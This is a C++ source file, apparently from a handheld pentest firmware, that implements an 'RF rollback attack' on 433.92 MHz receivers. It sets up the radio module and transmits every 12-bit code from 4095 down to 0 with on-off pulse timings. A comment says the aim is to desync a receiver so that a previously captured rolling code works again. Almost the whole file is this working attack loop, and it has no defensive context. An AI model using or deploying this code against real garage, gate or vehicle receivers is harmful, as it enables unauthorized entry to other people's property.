#include "rf_rollback.h"
#include "rf_utils.h"
#include "core/display.h"
#include <globals.h>

static float rb_freq = 433.92;

// Rollback attack — replays older rolling codes to desync the receiver
// so a previously captured code becomes valid again
void rf_rollback() {
    while (true) {
        options = {
            {"Start", []() { returnToMenu = false; }},
            {"Frequency: " + String(rb_freq, 2) + " MHz", []() {}},
            {"Back", []() { returnToMenu = true; }},
        };
        loopOptions(options);

        if (returnToMenu) return;

        int txpin;
        if (bruceConfigPins.rfModule == CC1101_SPI_MODULE) {
            txpin = bruceConfigPins.CC1101_bus.io0;
            if (!initRfModule("tx", rb_freq)) return;
        } else {
            txpin = bruceConfigPins.rfTx;
            if (!initRfModule("tx")) return;
        }

        pinMode(txpin, OUTPUT);
        setMHZ(rb_freq);

        // Replay older/rolling codes in descending order to trigger rollback
        for (int code = 4095; code >= 0 && !check(EscPress); code--) {
            digitalWrite(txpin, HIGH); delayMicroseconds(320);
            digitalWrite(txpin, LOW);  delayMicroseconds(320);

            for (int bit = 11; bit >= 0; bit--) {
                bool b = (code >> bit) & 1;
                digitalWrite(txpin, HIGH);
                delayMicroseconds(b ? 640 : 320);
                digitalWrite(txpin, LOW);
                delayMicroseconds(b ? 320 : 640);
            }

            digitalWrite(txpin, HIGH); delayMicroseconds(320);
            digitalWrite(txpin, LOW);  delayMicroseconds(2000);

            if (code % 256 == 0) {
                displayRedStripe(
                    String("Rollback code ") + String(code),
                    getComplementaryColor2(bruceConfig.priColor),
                    bruceConfig.priColor
                );
            }
        }

        digitalWrite(txpin, LOW);
        deinitRfModule();
    }
}